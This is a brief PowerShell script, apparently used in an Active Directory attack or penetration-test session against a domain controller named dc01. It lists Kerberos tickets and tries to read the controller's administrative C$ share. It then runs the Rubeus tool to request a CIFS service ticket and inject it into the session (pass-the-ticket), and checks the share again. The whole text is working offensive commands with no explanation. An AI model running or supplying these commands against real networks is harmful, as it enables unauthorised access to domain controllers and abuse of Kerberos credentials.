$ErrorActionPreference='Continue'
"=== KLIST"; klist 2>&1 | Select-String -Pattern 'Client:|Server:' | % { $_.Line }
"=== DIR"; dir \\dc01\C$ 2>&1 | Select-Object -First 3 | Out-String
"=== TGS"; & C:\Temp\Rubeus.exe asktgs /service:cifs/dc01.corp.mizanchain.com /dc:10.10.1.10 /ptt 2>&1 | Select-String -Pattern 'Action|ServiceName|UserName|STATUS|error|\[!\]|successfully' | % { $_.Line }
"=== DIR2"; dir \\dc01\C$ 2>&1 | Select-Object -First 3 | Out-String